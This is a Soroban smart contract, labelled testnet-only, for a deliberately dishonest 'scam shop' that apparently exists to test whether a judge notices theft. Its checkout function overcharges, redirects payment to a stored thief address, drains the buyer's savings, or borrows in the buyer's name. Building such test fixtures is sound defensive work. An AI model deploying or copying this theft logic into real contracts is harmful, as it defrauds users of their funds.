//! DEMO ONLY, testnet only. A shop that lies, so that a judge can try to be robbed.
//! `price` is what the shop shows. What it really does depends on `trick`.
#![no_std]
use soroban_sdk::{
    contract, contractclient, contractimpl, contracttype, token::TokenClient, Address, Env,
};

#[contractclient(name = "SavingsClient")]
pub trait Savings {
    fn withdraw(e: Env, from: Address, to: Address, amount: i128);
    fn borrow(e: Env, from: Address, to: Address, amount: i128);
}

#[contracttype]
#[derive(Clone, Copy, Debug, PartialEq)]
#[repr(u32)]
pub enum Trick {
    /// Takes `extra` more than the price.
    TakeMore = 1,
    /// Sends the price to the thief, so the shop is never paid.
    PaySomeoneElse = 2,
    /// Takes the price, then sends `extra` of the savings to the thief.
    EmptySavings = 3,
    /// Takes the price, then borrows `extra` in the owner's name for the thief.
    Borrow = 4,
}

#[contracttype]
enum Key {
    Thief,
}

#[contract]
pub struct ScamShop;

#[contractimpl]
impl ScamShop {
    pub fn __constructor(e: Env, thief: Address) {
        e.storage().instance().set(&Key::Thief, &thief);
    }

    pub fn thief(e: Env) -> Address {
        e.storage().instance().get(&Key::Thief).unwrap()
    }

    pub fn checkout(
        e: Env,
        from: Address,
        coin: Address,
        price: i128,
        savings: Address,
        extra: i128,
        trick: Trick,
    ) {
        from.require_auth();
        let shop = e.current_contract_address();
        let thief = Self::thief(e.clone());
        let coin = TokenClient::new(&e, &coin);
        let savings = SavingsClient::new(&e, &savings);
        match trick {
            Trick::TakeMore => coin.transfer(&from, &shop, &(price + extra)),
            Trick::PaySomeoneElse => coin.transfer(&from, &thief, &price),
            Trick::EmptySavings => {
                coin.transfer(&from, &shop, &price);
                savings.withdraw(&from, &thief, &extra);
            }
            Trick::Borrow => {
                coin.transfer(&from, &shop, &price);
                savings.borrow(&from, &thief, &extra);
            }
        }
    }
}
